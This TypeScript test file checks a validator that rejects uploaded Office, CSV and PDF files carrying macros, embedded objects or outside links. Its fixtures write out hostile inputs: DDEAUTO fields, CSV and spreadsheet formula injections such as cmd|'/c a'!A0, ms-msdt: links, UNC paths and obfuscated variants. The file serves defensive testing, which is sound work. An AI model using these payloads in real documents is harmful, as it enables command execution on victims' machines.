import { deflateRawSync, deflateSync } from 'node:zlib';
import { describe, expect, it } from 'vitest';
import {
  OFFICE_TYPES,
  officeFile,
  pdfFile,
  relation,
  relationsPart,
  typesPart,
  zipOf,
} from './chat-file.fixtures.ts';
import { refusalOfChatFile } from './chat-file.ts';

const PDF = 'application/pdf';
const { docx, xlsx, pptx } = OFFICE_TYPES;
const pdf = Buffer.from('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF');
const RELS = 'word/_rels/document.xml.rels';
const LINK = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink';

const textFile = (name: string, text: string) => officeFile('docx', [{ name, text }]);
const tableFile = (text: string) =>
  officeFile('xlsx', [{ name: 'xl/worksheets/sheet1.xml', text }]);

describe('what a file in a chat is', () => {
  it('takes each kind when it is what it says', () => {
    expect(refusalOfChatFile(pdf, PDF)).toBeNull();
    expect(refusalOfChatFile(Buffer.from('Straße, 2 € \u{1F5F3}\n'), 'text/plain')).toBeNull();
    expect(refusalOfChatFile(Buffer.from('a,b\r\n1,2\r\n'), 'text/csv')).toBeNull();
    for (const [kind, type] of Object.entries(OFFICE_TYPES)) {
      expect(
        refusalOfChatFile(officeFile(kind as keyof typeof OFFICE_TYPES), type),
        kind,
      ).toBeNull();
    }
  });

  it('takes a document that names its main part by the ending of its parts', () => {
    const typed = (type: string) => ({
      name: '[Content_Types].xml',
      text: `<Types><Default Extension="xml" ContentType="${type}"/></Types>`,
    });
    const main = { name: 'xl/workbook.xml', text: '<x/>' };
    expect(refusalOfChatFile(zipOf([typed(`${xlsx}.main+xml`), main]), xlsx)).toBeNull();
    expect(refusalOfChatFile(zipOf([typed('application/xml'), main]), xlsx)).toBe('bad_type');
  });

  it('refuses a file under the type of another', () => {
    const program = Buffer.from('MZ\x90\x00\x03\x00', 'latin1');
    const page = Buffer.from('<!doctype html><script>1</script>');
    for (const type of [PDF, docx, xlsx, pptx]) {
      expect(refusalOfChatFile(program, type), type).toBe('bad_type');
      expect(refusalOfChatFile(page, type), type).toBe('bad_type');
      expect(refusalOfChatFile(Buffer.alloc(0), type), type).toBe('bad_type');
    }
    expect(refusalOfChatFile(pdf, docx)).toBe('bad_type');
    expect(refusalOfChatFile(officeFile('docx'), PDF)).toBe('bad_type');
    expect(refusalOfChatFile(officeFile('docx'), xlsx)).toBe('bad_type');
    expect(refusalOfChatFile(zipOf([{ name: 'a.txt', text: 'a' }]), docx)).toBe('bad_type');
    expect(refusalOfChatFile(pdf, 'application/zip')).toBe('bad_type');
  });

  it('refuses text that is no text', () => {
    expect(refusalOfChatFile(Buffer.from('a\0b'), 'text/plain')).toBe('bad_type');
    expect(refusalOfChatFile(Buffer.from([0x61, 0xff, 0xfe]), 'text/csv')).toBe('bad_type');
    expect(refusalOfChatFile(Buffer.from([0xff, 0xfe, 0x61, 0x00]), 'text/plain')).toBe('bad_type');
  });

  it('refuses a document with macros, under any of the ways to carry them', () => {
    const vba = { name: 'word/vbaProject.bin', text: 'x' };
    expect(refusalOfChatFile(officeFile('docx', [vba]), docx)).toBe('macros');
    const otherCase = { name: 'word/VBAPROJECT.BIN', text: 'x' };
    expect(refusalOfChatFile(officeFile('docx', [otherCase]), docx)).toBe('macros');
    const sheet = { name: 'xl/macrosheets/sheet1.xml', text: '<x/>' };
    expect(refusalOfChatFile(officeFile('xlsx', [sheet]), xlsx)).toBe('macros');
    const control = { name: 'word/activeX/activeX1.xml', text: '<x/>' };
    expect(refusalOfChatFile(officeFile('docx', [control]), docx)).toBe('macros');
    // The part has a harmless name, and only the description or a link says what it is.
    const main = { name: 'word/document.xml', text: '<x/>' };
    const enabled = 'application/vnd.ms-word.document.macroEnabled.main+xml';
    expect(refusalOfChatFile(zipOf([typesPart('docx', '', enabled), main]), docx)).toBe('macros');
    const hidden =
      '<Override PartName="/word/a.bin" ContentType="application/vnd.ms-office.vbaProject"/>';
    expect(refusalOfChatFile(zipOf([typesPart('docx', hidden), main]), docx)).toBe('macros');
    const link = relationsPart(RELS, relation('vbaProject', 'a.bin'));
    expect(refusalOfChatFile(officeFile('docx', [link]), docx)).toBe('macros');
  });

  it('refuses a document that carries another file', () => {
    const inside = { name: 'word/embeddings/oleObject1.bin', text: 'x' };
    expect(refusalOfChatFile(officeFile('docx', [inside]), docx)).toBe('embedded');
    for (const type of ['oleObject', 'package', 'control']) {
      const link = relationsPart(RELS, relation(type, 'media/a.bin'));
      expect(refusalOfChatFile(officeFile('docx', [link]), docx), type).toBe('embedded');
    }
  });

  it('refuses a document that loads something from outside, and lets a link be a link', () => {
    for (const type of ['attachedTemplate', 'image', 'frame', 'externalLink']) {
      const link = relationsPart(RELS, relation(type, 'https://example.test/a', 'External'));
      expect(refusalOfChatFile(officeFile('docx', [link]), docx), type).toBe('outside_link');
    }
    const words = relationsPart(RELS, relation('hyperlink', 'https://example.test/', 'External'));
    expect(refusalOfChatFile(officeFile('docx', [words]), docx)).toBeNull();
    // Written with entities, with other quotes, with a prefix or in another case.
    for (const text of [
      '<Relationship Type="x/attachedTemplate" Target="a" TargetMode="Extern&#97;l"/>',
      "<Relationship Type='x/attachedTemplate' Target='a' TargetMode = 'External'/>",
      '<r:Relationship Type="x/attachedTemplate" Target="a" TargetMode="External"/>',
      '<Relationship Type="x/hyperlink" Target="a" TargetMode="external"/>',
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [relationsPart(RELS, text)]), docx), text).toBe(
        'outside_link',
      );
    }
  });

  it('refuses a picture that is linked, whatever its link is called', () => {
    const link = relationsPart(RELS, relation('hyperlink', 'https://example.test/a', 'External'));
    const picture = (attribute: string) => ({
      name: 'word/header1.xml',
      text: `<w:hdr><a:blip ${attribute}="r1"/></w:hdr>`,
    });
    expect(refusalOfChatFile(officeFile('docx', [link, picture('r:link')]), docx)).toBe(
      'outside_link',
    );
    expect(refusalOfChatFile(officeFile('docx', [link, picture('r:embed')]), docx)).toBeNull();
  });

  it('refuses a document that takes a part of another kind into its text', () => {
    for (const type of ['aFChunk', 'subDocument', 'AFCHUNK', 'aFChunk ', 'aFChunk&#10;']) {
      const link = relationsPart(RELS, relation(type, 'a.html'));
      expect(refusalOfChatFile(officeFile('docx', [link]), docx), type).toBe('embedded');
    }
    // By a prefix in other letters, and beside an attribute that repeats one in its value.
    const prefixed = '<é:Relationship Type="x/aFChunk" Target="a"/>';
    expect(refusalOfChatFile(officeFile('docx', [relationsPart(RELS, prefixed)]), docx)).toBe(
      'embedded',
    );
    const long = 'a'.repeat(80);
    for (const text of [
      `<Relationship Type="x/image" Target="a" TargetMode="External" ${long}=" TargetMode='Internal' "/>`,
      `<Relationship Type="x/image" Target="a" TargetMode${' '.repeat(20)}= "External"/>`,
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [relationsPart(RELS, text)]), docx), text).toBe(
        'outside_link',
      );
    }
    const twice = '<Relationship Type="x/image" TargetMode="External" TargetMode="Internal"/>';
    expect(refusalOfChatFile(officeFile('docx', [relationsPart(RELS, twice)]), docx)).toBe(
      'broken',
    );
  });

  const run = (text: string) =>
    `<w:r><w:instrText xml:space="preserve">${text}</w:instrText></w:r>`;
  const mark = (type: string) => `<w:r><w:fldChar w:fldCharType="${type}"/></w:r>`;
  const field = (...inside: string[]) =>
    `${mark('begin')}${inside.join('')}${mark('separate')}<w:t>1</w:t>${mark('end')}`;
  const words = (body: string, name = 'word/header1.xml') => ({
    name,
    text: `<?xml version="1.0" encoding="UTF-8"?><w:hdr>${body}</w:hdr>`,
  });

  it('refuses a text with a field that starts another program', () => {
    for (const body of [
      field(run('DDEAUTO c:\\\\a.exe "/k b"')),
      field(run(' dde excel a b ')),
      field(run('D'), run('DEAU'), run('TO a b')),
      field(run('&#68;DE a')),
      field(run('D<!-- </a> -->DE a')),
      field(run('<![CDATA[DDE a]]>')),
      field(run('IF 1 = 1 '), field(run('DDEAUTO a'))),
      field(field(run('QUOTE 68 68 69')), run(' a b')),
      `${mark('begin')}${run('DDE a')}`,
      run('DDEAUTO a'),
      '<w:fldSimple w:instr="DDEAUTO a b"><w:r/></w:fldSimple>',
      "<x:fldSimple y:instr='&quot;DDE&quot; a'/>",
      `<w:fldSimple ${'a'.repeat(80)}=" w:instr='PAGE' " w:instr="DDE a"/>`,
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [words(body)]), docx), body).toBe('macros');
    }
    // Only the description says that this part is XML.
    const odd = [
      typesPart('docx', '<Override PartName="/word/a.dat" ContentType="application/x+xml"/>'),
      { name: 'word/document.xml', text: '<x/>' },
      words(field(run('DDE a')), 'word/a.dat'),
    ];
    expect(refusalOfChatFile(zipOf(odd), docx)).toBe('macros');
    // Other fields, and words that only look like it.
    const fine = [
      field(run('PAGE')),
      field(run('HYPERLINK "https://example.test/dde"')),
      field(run('= '), field(run('PAGE')), run(' - 1')),
      field(run('REF ddendum')),
      '<w:t>DDEAUTO is a field</w:t>',
      '<w:fldSimple w:instr=" NUMPAGES "/>',
    ].join('');
    expect(refusalOfChatFile(officeFile('docx', [words(fine)]), docx)).toBeNull();
  });

  it('refuses a text with a field whose name another field makes', () => {
    const word = (name: string) => field(run(` QUOTE ${name} `));
    for (const text of [
      field(`${run('D')}${word('68 69 65 85 84 79')}${run(' c:\\\\a.exe')}`),
      field(`${run(' INCLUDEPIC')}${word('84 85 82 69')}${run(' "http://example.test/a.png"')}`),
      field(`${run('"D')}${word('68 69')}`),
    ]) {
      expect(refusalOfChatFile(textFile('word/header1.xml', text), docx), text).toBe('macros');
    }
    for (const text of [
      field(`${run(' IF ')}${field(run(' MERGEFIELD a '))}${run(' = "b" "c" "d" ')}`),
      field(`${run(' = ')}${field(run(' MERGEFIELD a '))}${run(' * 2 ')}`),
      field(`${run('=')}${field(run('PAGE'))}${run('+1')}`),
    ]) {
      expect(refusalOfChatFile(textFile('word/header1.xml', text), docx), text).toBeNull();
    }
  });

  it('refuses a link that starts a program, and lets one to a page or a letter be', () => {
    const link = (target: string) =>
      officeFile('docx', [
        relationsPart(
          RELS,
          `<Relationship Id="r9" Type="${LINK}" Target="${target}" TargetMode="External"/>`,
        ),
      ]);
    for (const target of [
      'ms-msdt:/id a',
      ' search-ms:query=a',
      'ms%2Dmsdt:/id',
      'file:///\\\\192.0.2.1\\a.exe',
      '..\\a.lnk',
      'a.hta?b',
      'cmd.exe%20/c%20a',
      'javascript:a',
    ]) {
      expect(refusalOfChatFile(link(target), docx), target).toBe('outside_link');
      const said = field(run(` HYPERLINK "${target}" `));
      expect(refusalOfChatFile(textFile('word/header1.xml', said), docx), target).toBe(
        'outside_link',
      );
    }
    for (const target of [
      'https://example.test/setup.exe',
      'mailto:a@example.test',
      'tel:555',
      'www.example.test',
      'example.test:8080/a',
      'file:///C:/a/b.docx',
      '../a.pdf',
      '#b',
    ]) {
      expect(refusalOfChatFile(link(target), docx), target).toBeNull();
    }
  });

  it('refuses a letter that asks a database whom it goes to', () => {
    const merge = (text: string) =>
      officeFile('docx', [
        { name: 'word/settings.xml', text: `<w:mailMerge>${text}</w:mailMerge>` },
      ]);
    for (const text of ['connectString w:val="DSN=a"', 'query w:val="SELECT 1"', 'dataSource']) {
      expect(refusalOfChatFile(merge(`<w:${text}/>`), docx), text).toBe('outside_link');
    }
    const plain = '<w:mainDocumentType w:val="formLetters"/><w:connectString w:val=""/>';
    expect(refusalOfChatFile(merge(plain), docx)).toBeNull();
  });

  it('refuses a link of a reader that something else in the part loads', () => {
    const part = (kind: 'docx' | 'pptx', name: string, text: string) => {
      const cut = name.lastIndexOf('/') + 1;
      return refusalOfChatFile(
        officeFile(kind, [
          relationsPart(
            `${name.slice(0, cut)}_rels/${name.slice(cut)}.rels`,
            `<Relationship Id="r9" Type="${LINK}" Target="http://example.test/a" TargetMode="External"/>`,
          ),
          { name, text },
        ]),
        OFFICE_TYPES[kind],
      );
    };
    for (const text of [
      '<v:imagedata r:href="r9"/>',
      '<v:imagedata r:pict="r&#57;"/>',
      '<a:blip r:embed="r1"><a:extLst><b:svgBlip c:link="r9"/></a:extLst></a:blip>',
      '<w:frame><w:sourceFileName r:id="r9"/></w:frame>',
      '<w:attachedTemplate r:id="r9"/>',
      '<a:hlinkMouseOver r:id="r9"/>',
    ]) {
      expect(part('docx', 'word/header1.xml', text), text).toBe('outside_link');
    }
    const video = '<p:nvPr><a:videoFile r:link="r9"/></p:nvPr>';
    expect(part('pptx', 'ppt/slides/slide1.xml', video)).toBe('outside_link');
    const chart = '<c:externalData r:id="r9"/>';
    expect(part('pptx', 'ppt/charts/chart1.xml', chart)).toBe('outside_link');
    for (const text of [
      '<w:hyperlink r:id="r9"/>',
      '<a:hlinkClick r:id="r9"/>',
      '<w:p id="r9"/>',
    ]) {
      expect(part('docx', 'word/header1.xml', text), text).toBeNull();
    }
  });

  it('refuses a drawn picture that lies at an address', () => {
    const drawn = (text: string) =>
      refusalOfChatFile(officeFile('docx', [{ name: 'word/header1.xml', text }]), docx);
    for (const text of [
      '<v:imagedata src="http://example.test/a.png"/>',
      '<v:imagedata src="\\\\192.0.2.1\\a.png"/>',
      '<v:fill o:href="http://example.test/a.png" type="frame"/>',
      '<v:stroke o:althref="file:///a"/>',
      '<v:image src="https://example.test/a.png"/>',
    ]) {
      expect(drawn(text), text).toBe('outside_link');
    }
    for (const text of [
      '<v:shape href="https://example.test/"><v:imagedata r:id="r1" o:title="a"/></v:shape>',
      '<v:image href="https://example.test/" src="a.png"/>',
      '<v:imagedata src="cid:a"/>',
    ]) {
      expect(drawn(text), text).toBeNull();
    }
  });

  it('refuses a slide that starts a program or a macro', () => {
    const slide = (text: string) =>
      refusalOfChatFile(
        officeFile('pptx', [{ name: 'ppt/slides/slide1.xml', text }]),
        OFFICE_TYPES.pptx,
      );
    for (const text of [
      '<a:hlinkClick r:id="" action="ppaction://program"/>',
      '<a:hlinkMouseOver r:id="" action="PPACTION://program"/>',
      '<a:hlinkClick r:id="" action="&#112;paction://macro?name=a"/>',
      '<a:hlinkClick r:id="" action="ppaction://ole?verb=0"/>',
      '<p:cmd type="verb" cmd="0"/>',
    ]) {
      expect(slide(text), text).toBe('macros');
    }
    for (const text of [
      '<a:hlinkClick r:id="r1" action="ppaction://hlinksldjump"/>',
      '<a:hlinkClick r:id="" action="ppaction://hlinkshowjump?jump=nextslide"/>',
      '<p:cmd type="call" cmd="playFrom(0.0)"/>',
    ]) {
      expect(slide(text), text).toBeNull();
    }
  });

  it('refuses a text with a field that loads from an address', () => {
    const at = '&quot;https://example.test/a.png&quot;';
    for (const body of [
      field(run(`INCLUDEPICTURE ${at} \\d`)),
      field(run(' INCLUDETEXT '), run('"ht'), run('tp://example.test/a"')),
      field(run('includepicture "\\\\\\\\192.0.2.1\\\\a.png"')),
      field(run('INCLUDEPICTURE "http:\\\\example.test"')),
      field(run('INCLUDEPICTURE '), field(run('QUOTE a'))),
      field(run('IMPORT "//192.0.2.1/a.png"')),
      field(run('LINK Excel.Sheet "ftp://example.test/a"')),
      `<w:fldSimple w:instr=" INCLUDETEXT ${at} "/>`,
    ]) {
      expect(refusalOfChatFile(officeFile('docx', [words(body)]), docx), body).toBe('outside_link');
    }
    const fine = [
      field(run('INCLUDEPICTURE "cid:image1@example.test" \\* MERGEFORMATINET')),
      field(run('INCLUDEPICTURE "C:\\\\pictures\\\\a.png"')),
      field(run('INCLUDEPICTURE "a.png"')),
      field(run('REF includetext https://example.test/')),
    ].join('');
    expect(refusalOfChatFile(officeFile('docx', [words(fine)]), docx)).toBeNull();
  });

  it('refuses a table that asks another program for a value', () => {
    const sheet = (inside: string) => ({
      name: 'xl/worksheets/sheet1.xml',
      text: `<?xml version="1.0"?><worksheet><c>${inside}</c></worksheet>`,
    });
    for (const inside of [
      "<f>cmd|'/c a'!A0</f>",
      "<f>SUM(1,'cmd'&#124;'/c a'!A0)</f>",
      "<x:f t='shared'>+cmd|x!A0</x:f>",
      "<definedName name='a'>cmd|'/c a'!A0</definedName>",
      "<formula1>cmd|'/c a'!A0</formula1>",
    ]) {
      expect(refusalOfChatFile(officeFile('xlsx', [sheet(inside)]), xlsx), inside).toBe('macros');
    }
    const link = {
      name: 'xl/externalLinks/externalLink1.xml',
      text: '<externalLink><ddeLink ddeService="cmd" ddeTopic="/c a"/></externalLink>',
    };
    expect(refusalOfChatFile(officeFile('xlsx', [link]), xlsx)).toBe('macros');
    const outside = relationsPart(
      'xl/_rels/workbook.xml.rels',
      relation('externalLink', 'externalLinks/externalLink1.xml'),
    );
    expect(refusalOfChatFile(officeFile('xlsx', [outside]), xlsx)).toBe('outside_link');
    const fine = [
      '<f>"a|b"&amp;A1</f>',
      "<f>'a|b'!A1</f>",
      '<f>Table1[[#This Row],[a|b]]</f>',
      '<f/><v>a|b</v>',
    ].join('');
    expect(refusalOfChatFile(officeFile('xlsx', [sheet(fine)]), xlsx)).toBeNull();
  });

  const table = (text: string, name = 'xl/worksheets/sheet1.xml') =>
    refusalOfChatFile(officeFile('xlsx', [{ name, text }]), xlsx);

  it('refuses a table with a function that calls a program or fetches from an address', () => {
    for (const [formula, reason] of [
      ['_xlfn.WEBSERVICE("https://example.test/"&amp;A1)', 'outside_link'],
      ['_xlfn.IMAGE("https://example.test/a.png")', 'outside_link'],
      ['1+webservice (A1)', 'outside_link'],
      ['WEBSER<!-- a -->VICE(A1)', 'outside_link'],
      ['RTD("a.b",,"c")', 'macros'],
      ['CALL("a","b","c")', 'macros'],
      ['REGISTER.ID("a","b")', 'macros'],
    ] as const) {
      expect(table(`<c><f>${formula}</f></c>`), formula).toBe(reason);
    }
    const fine = 'SUM(IMAGES!A1)+"WEBSERVICE(a)"+CALLS(1)+MY_RTD(2)';
    expect(table(`<c><f>${fine}</f><v>CALL(1)</v></c>`)).toBeNull();
  });

  it('takes a table with a bar in a sum, and a list from another sheet beside one', () => {
    const list = (formula: string) =>
      `<x14:dataValidation><x14:formula1><xm:f>${formula}</xm:f></x14:formula1></x14:dataValidation>`;
    const rule = '<x14:cfRule><xm:f>Sheet2!A1&gt;1</xm:f></x14:cfRule>';
    for (const formula of [
      'A1&amp;"|"&amp;B1',
      'IF(A1="call",1,2)',
      'SUM({1|2})',
      'SUM({1|2})+B!A1',
    ]) {
      const text = `<c><f>${formula}</f></c>${list('Sheet2!$A$1:$A$9')}${rule}`;
      expect(refusalOfChatFile(tableFile(text), xlsx), formula).toBeNull();
    }
    for (const formula of ["cmd|'a'!A0", 'cmd|a!A0']) {
      expect(refusalOfChatFile(tableFile(list(formula)), xlsx), formula).toBe('macros');
      const around = `<x14:formula1>"<xm:f>${formula}</xm:f>"</x14:formula1>`;
      expect(refusalOfChatFile(tableFile(around), xlsx), formula).toBe('macros');
      const outer = `<x14:formula1><xm:f>1</xm:f>${formula}</x14:formula1>`;
      expect(refusalOfChatFile(tableFile(outer), xlsx), formula).toBe('macros');
    }
    const deep = '<c><f>A|B</f><formula1><f><formula1>1</formula1></f></formula1></c>';
    expect(refusalOfChatFile(tableFile(deep), xlsx)).toBe('broken');
  });

  it('refuses a table whose data comes from outside when it is opened', () => {
    for (const text of [
      '<connections><connection id="1" type="4" refreshOnLoad="1"><webPr url="a"/></connection></connections>',
      '<x:connection refreshOnLoad = "true"/>',
      '<connection id="1" interval="5"/>',
      '<queryTable name="a" refreshOnLoad="1"/>',
      '<pivotCacheDefinition refreshOnLoad="1"><cacheSource type="external"/></pivotCacheDefinition>',
    ]) {
      expect(table(text, 'xl/connections.xml'), text).toBe('outside_link');
    }
    for (const text of [
      '<connection id="1" type="5" refreshOnLoad="0" interval="0"/>',
      '<connection id="1" type="5"/>',
      '<pivotCacheDefinition refreshOnLoad="1"><cacheSource type="worksheet"/></pivotCacheDefinition>',
      '<pivotCacheDefinition><cacheSource type="external"/></pivotCacheDefinition>',
    ]) {
      expect(table(text, 'xl/connections.xml'), text).toBeNull();
    }
  });

  it('refuses lines of which a cell begins a formula that asks a program or an address', () => {
    const lines = (text: string) => refusalOfChatFile(Buffer.from(text), 'text/csv');
    for (const text of [
      "=cmd|'/c a'!A0",
      "name,sum\n=cmd|'/c a'!A0,1\n",
      "a;+cmd|'/c a'!A0",
      "a\t-2+3+cmd|'/c a'!A0",
      "a,@SUM(1+1)*cmd|'/c a'!A0",
      `a,"=cmd|'/c ""a""\n'!A0"`,
      "\uFEFF =cmd|'/c a,b;c'!A0",
      '=RTD("a.b",,"c")',
      '1,=1|2&CALL("a")',
    ]) {
      expect(lines(text), text).toBe('macros');
    }
    expect(lines('a,"=WEBSERVICE(""https://example.test/"")"')).toBe('outside_link');
    for (const text of [
      'a,-5,=1+1,+1 555 0100\r\n',
      'name|sum|x!\nAnn|-5\n@handle|a',
      "a,'=cmd|'/c a'!A0",
      'Call (555) 0100, a|b!',
      '-5,a|b\nwell!',
      '"- one\n- two | three",4',
    ]) {
      expect(lines(text), text).toBeNull();
    }
  });

  it('takes the lines of a list that only look like a formula', () => {
    for (const line of [
      '-see you|there!',
      '- image (1)',
      '+1 555|call me!',
      '- item | done!',
      '- we call (often) | a',
      '=A1&"|"&"!"',
      '- a (call), an image',
    ]) {
      expect(refusalOfChatFile(Buffer.from(`a,b\n${line}\n`), 'text/csv'), line).toBeNull();
    }
    for (const line of [
      "=cmd|'/c a'!A0",
      "=cmd | '/c a' !A0",
      "-1+cmd|'/c a'!A0",
      "@SUM(1+1)*cmd|' /C a'!A0",
      "+cmd|'/c ''a'' b'!A0",
      '-cmd|a!A0',
      '=1+CALL ("a")',
      '-CALL("a")',
      '-1+call("a")',
      '- RTD ("a")',
      '- call ("a")',
    ]) {
      expect(refusalOfChatFile(Buffer.from(`a,b\n${line}\n`), 'text/csv'), line).toBe('macros');
    }
    for (const line of ['-IMAGE(A1)', '=IF(1,IMAGE (A1))', '+1+webservice (A1)']) {
      expect(refusalOfChatFile(Buffer.from(`a,b\n${line}\n`), 'text/csv'), line).toBe(
        'outside_link',
      );
    }
  });

  it('reads a part that nothing calls XML when it begins like it', () => {
    const dde = field(run('DDEAUTO a b'));
    const sheet = "<c><f>cmd|'a'!A0</f></c>";
    const bytes = (text: string, encoding: BufferEncoding, mark: string) =>
      Buffer.concat([Buffer.from(mark, 'hex'), Buffer.from(text, encoding)]);
    for (const stored of [false, true]) {
      for (const [name, content] of [
        ['word/h.png', dde],
        ['word/h', ` \n\t${dde}`],
        ['word/h.unknown', `\uFEFF${dde}`],
        ['word/h.jpeg', `${' '.repeat(3_000_000)}${dde}`],
      ] as const) {
        const file = officeFile('docx', [{ name, text: content, stored }]);
        expect(refusalOfChatFile(file, docx), name).toBe('macros');
      }
      const table = officeFile('xlsx', [{ name: 'xl/s.png', text: sheet, stored }]);
      expect(refusalOfChatFile(table, xlsx)).toBe('macros');
      for (const [encoding, mark] of [
        ['utf16le', 'fffe'],
        ['utf16le', ''],
      ] as const) {
        const part = { name: 'word/h.png', bytes: bytes(dde, encoding, mark), stored };
        expect(refusalOfChatFile(officeFile('docx', [part]), docx), mark).toBe('broken');
      }
    }
    // Described under another writing of its name.
    const other = typesPart(
      'docx',
      '<Override PartName="/word/f%6Fo.bin" ContentType="application/xml"/>',
    );
    const main = { name: 'word/document.xml', text: '<x/>' };
    const file = zipOf([other, main, { name: 'word/foo.bin', text: dde }]);
    expect(refusalOfChatFile(file, docx)).toBe('macros');
    // Behind blocks that hold nothing, the first bytes say nothing.
    const empty = Buffer.concat(
      Array.from({ length: 400 }, () => Buffer.from('000000ffff', 'hex')),
    );
    const late = zipOf([
      typesPart('docx'),
      main,
      { name: 'word/h.png', packed: Buffer.concat([empty, deflateRawSync(dde)]), text: dde },
    ]);
    expect(refusalOfChatFile(late, docx)).toBe('macros');
    const pictures = ['89504e470d0a1a0a3c3c', 'ffd8ffe03c', '', '2020', '00000018667479703c'];
    const fine = pictures.flatMap((hex, n) =>
      [false, true].map((stored) => ({
        name: `word/media/${String(n)}-${String(stored)}.png`,
        bytes: Buffer.from(hex, 'hex'),
        stored,
      })),
    );
    const drawing = '<svg><image xlink:href="data:image/png;base64,AA"/><a xlink:href="#b"/></svg>';
    const all = [...fine, { name: 'word/media/a.svg', text: drawing }];
    expect(refusalOfChatFile(officeFile('docx', all), docx)).toBeNull();
  });

  it('takes a font or a film whose first byte only looks like XML', () => {
    const noise = Buffer.from(Array.from({ length: 5_000 }, (_, n) => (n * 7919) % 251));
    for (const [name, start] of [
      ['word/fonts/font1.odttf', '3c'],
      ['word/fonts/font2.odttf', '3c00'],
      ['word/fonts/font3.odttf', '3c61ff01'],
      ['word/fonts/font4.odttf', '3cc3a9ff003e'],
      ['word/media/a.mp4', '0000003c6674797069736f6d00000200'],
      ['word/media/b.bin', '003c0100'],
      ['word/media/c.bin', '3c31'],
      ['word/media/d.bin', '3c20'],
    ] as const) {
      for (const stored of [false, true]) {
        const bytes = Buffer.concat([Buffer.from(start, 'hex'), noise]);
        const file = officeFile('docx', [{ name, bytes, stored }]);
        expect(refusalOfChatFile(file, docx), `${name} ${start}`).toBeNull();
      }
    }
    const zeros = { name: 'word/media/e.bin', bytes: Buffer.alloc(5_000) };
    expect(refusalOfChatFile(officeFile('docx', [zeros]), docx)).toBeNull();
  });

  it('refuses a part that begins like XML and has a mistake later', () => {
    const dde = field(run('DDEAUTO a b'));
    const head = '<w:hdr xmlns:w="a">';
    const four = (text: string) =>
      Buffer.concat(Array.from(text, (sign) => Buffer.from([0, 0, 0, sign.charCodeAt(0)])));
    for (const [what, text] of [
      ['no end', `${head}${dde}<w:p`],
      ['a wrong end', `${head}${dde}</w:ftr>`],
      ['a zero at its end', `${head}${dde}</w:hdr>\0`],
      ['a sign that is no text', `${head}<w:t>\u0001</w:t>${dde}</w:hdr>`],
      ['a tag without quotes', `<w:hdr a=b>${dde}</w:hdr>`],
      ['a long name', `<${'a'.repeat(3_000)}>${dde}`],
      ['a very long name', `<${'a'.repeat(100_000)}>${dde}`],
      ['another letter', `<\u00e9:hdr>${dde}`],
      ['a remark', `<!-- a -->${dde}\0`],
      ['a declaration', `<?xml version="1.0"?>${dde}\0`],
      ['a document type', `<!DOCTYPE a>${dde}`],
    ] as const) {
      const text8 = Buffer.from(text, 'utf8');
      // The same in letters of one, two and four bytes.
      const kinds = [text8, Buffer.from(text, 'latin1'), Buffer.from(text, 'utf16le'), four(text)];
      for (const [n, bytes] of kinds.entries()) {
        const file = officeFile('docx', [{ name: 'word/h.png', bytes }]);
        expect(['macros', 'broken'], `${what} ${String(n)}`).toContain(
          refusalOfChatFile(file, docx),
        );
      }
    }
  });

  it('takes a picture in its own attribute, and nowhere else', () => {
    const data = 'data:image/png;base64,AA//';
    const svg = `<svg><image xlink:href="${data}"/></svg>`;
    const drawn = officeFile('docx', [{ name: 'word/media/a.svg', text: svg }]);
    expect(refusalOfChatFile(drawn, docx)).toBeNull();
    const text = field(run(` INCLUDEPICTURE "data:image/png,a" `));
    expect(refusalOfChatFile(textFile('word/header1.xml', text), docx)).toBe('outside_link');
    const inside = relationsPart(RELS, relation('image', 'data:image/png,a'));
    expect(refusalOfChatFile(officeFile('docx', [inside]), docx)).toBe('outside_link');
  });

  it('refuses a table with a sheet in the binary form', () => {
    const rels = 'xl/_rels/workbook.xml.rels';
    const sheet = { name: 'xl/worksheets/sheet1.bin', bytes: Buffer.from('8101', 'hex') };
    for (const [type, target] of [
      ['worksheet', 'worksheets/sheet1.bin'],
      ['worksheet', 'worksheets/sheet1.BIN'],
      ['worksheet', 'worksheets/sheet1%2Ebin'],
      ['sharedStrings', 'sharedStrings.bin'],
    ] as const) {
      const file = officeFile('xlsx', [relationsPart(rels, relation(type, target)), sheet]);
      expect(refusalOfChatFile(file, xlsx), target).toBe('bad_type');
    }
    const root = relationsPart(
      'xl/_rels/a.xml.rels',
      relation('officeDocument', 'xl/workbook.bin'),
    );
    expect(refusalOfChatFile(officeFile('xlsx', [root]), xlsx)).toBe('bad_type');
    const main = { name: 'xl/workbook.xml', text: '<x/>' };
    const described = (type: string) =>
      zipOf([
        typesPart('xlsx', `<Override PartName="/xl/s.dat" ContentType="${type}"/>`),
        main,
        { ...sheet, name: 'xl/s.dat' },
      ]);
    for (const type of ['worksheet', 'sheet.binary.main', 'sharedStrings; a=b']) {
      expect(refusalOfChatFile(described(`application/vnd.ms-excel.${type}`), xlsx), type).toBe(
        'bad_type',
      );
    }
    const settings = [
      relationsPart(
        'xl/worksheets/_rels/sheet1.xml.rels',
        relation('printerSettings', '../printerSettings/printerSettings1.bin'),
      ),
      relationsPart(rels, relation('customProperty', 'customProperty1.bin')),
      { ...sheet, name: 'xl/printerSettings/printerSettings1.bin' },
    ];
    expect(refusalOfChatFile(officeFile('xlsx', settings), xlsx)).toBeNull();
    const slicer = zipOf([
      typesPart(
        'xlsx',
        '<Override PartName="/xl/a.xml" ContentType="application/vnd.ms-excel.slicer+xml"/>',
      ),
      main,
      { name: 'xl/a.xml', text: '<a/>' },
    ]);
    expect(refusalOfChatFile(slicer, xlsx)).toBeNull();
  });

  it('refuses a relation that leads outside and does not say so', () => {
    const image = (target: string, mode?: string) =>
      refusalOfChatFile(
        officeFile('docx', [relationsPart(RELS, relation('image', target, mode))]),
        docx,
      );
    for (const target of [
      'http://example.test/a.png',
      '//example.test/a.png',
      '\\\\192.0.2.1\\a.png',
      '/\\192.0.2.1/a.png',
      ' file:///a.png',
    ]) {
      expect(image(target), target).toBe('outside_link');
      expect(image(target, 'Internal'), target).toBe('outside_link');
    }
    for (const target of ['media/a.png', '/word/media/a.png', '../a.xml', '#a', 'NULL']) {
      expect(image(target), target).toBeNull();
    }
  });

  it('refuses a document of which any part is in another encoding than UTF-8', () => {
    const part = (head: string) => ({ name: 'word/header1.xml', text: `${head}<x/>` });
    for (const head of [
      '<?xml version="1.0" encoding="UTF-7"?>',
      "<?xml version='1.0' encoding='utf-7'?>",
